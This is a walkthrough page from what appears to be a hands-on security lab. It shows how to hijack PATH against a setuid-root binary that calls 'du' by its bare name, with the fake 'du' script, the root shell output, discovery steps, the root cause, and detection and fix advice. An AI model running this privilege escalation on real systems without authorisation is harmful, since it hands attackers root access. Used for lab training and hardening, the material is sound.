# C04 · Station A — SUID trigger · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Next:** [[C04-Station-B-Cron-PATH]]
> **Host:** `hollow-fileproc-01` (`target-suid`) · **Target:** `/usr/local/bin/logstats` (SUID root)
> **The bug:** setuid `logstats` calls `du` by its bare name, so a `du` you place first on `PATH` runs as root.

The SUID face of PATH hijacking — you already ran it as [[C01-Station-C-PATH-Hijack]]; here it is named as the first PATH trigger. It is **not** on the ops host — play it on `target-suid`.

---

## 1. Exploit — do this first

```bash
labuser1@target-suid:~$ echo '#!/bin/sh' > /tmp/du
labuser1@target-suid:~$ echo 'exec /bin/sh -p' >> /tmp/du
labuser1@target-suid:~$ chmod +x /tmp/du
labuser1@target-suid:~$ PATH=/tmp:$PATH /usr/local/bin/logstats
sh-5.2# id
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
sh-5.2# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
```

| Token | What it does |
|---|---|
| `/tmp/du` | your fake `du` — just `exec /bin/sh -p`; `/tmp` is writable |
| `PATH=/tmp:$PATH` | puts `/tmp` first for this one command, so `du` resolves to yours |
| `/usr/local/bin/logstats` | the SUID-root binary; it runs `du` by bare name |
| `-p` | harmless here but **not required** — `logstats` does `setuid(0)`, so the process is already real uid 0 (see §3) |

---

## 2. How you find it

```bash
labuser1@target-suid:~$ find / -perm -u=s -type f 2>/dev/null
/usr/local/bin/logstats
labuser1@target-suid:~$ ls -l /usr/local/bin/logstats
-rwsr-xr-x 1 root root ... /usr/local/bin/logstats
labuser1@target-suid:~$ strings /usr/local/bin/logstats | grep -i du
du -sh /var/log ...
```

The `s` bit means a root EUID; `strings` shows `du` with no leading `/`, so the lookup is yours to win.

## 3. Why it works

`logstats` runs `setuid(0); setgid(0);` then `system("du -sh /var/log …")`, which is `/bin/sh -c "du …"`. The shell searches `$PATH` left to right and runs the first `du` it finds — yours. Because `logstats` set the **real** uid to 0, your `du` (and the shell it execs) is full root, so `-p` is not strictly needed. The whole left-to-right derivation lives on [[C01-Station-C-PATH-Hijack]].

## 4. Pitfalls

- Forgetting `chmod +x /tmp/du` → the shell skips your file and runs `/usr/bin/du`.
- Naming the file anything but `du` misses; the binary looks up that exact name.
- `PATH=/tmp:$PATH` applies to that one command only; your prompt's `PATH` is unchanged.

## 5. Detect & fix

- **Detect:** flag any SUID binary that shells out to a bare command name — `find / -perm -4000 -type f`, then review each for `system(`/`popen(` with bare names. Full recipes in [[Blue-Team-Playbook]].
- **Fix:** call `/usr/bin/du` by absolute path (or `execve` with a clean `PATH`), and drop the SUID bit if the tool does not need it. Deeper hardening in [[Blue-Team-Playbook]].

## 6. What you learned

- A SUID binary that runs a bare command name hands you the lookup — same root cause (CWE-426) as the cron, sudo, and service triggers in this chapter.
- `-p` matters only when a binary raises EUID but not UID; `logstats` raises both, so plain `/bin/sh` is already root.
- Next trigger is the same search on a clock: [[C04-Station-B-Cron-PATH]].

> Next: [[C04-Station-B-Cron-PATH]] · Related: [[C01-Station-C-PATH-Hijack]] · [[Blue-Team-Playbook]]
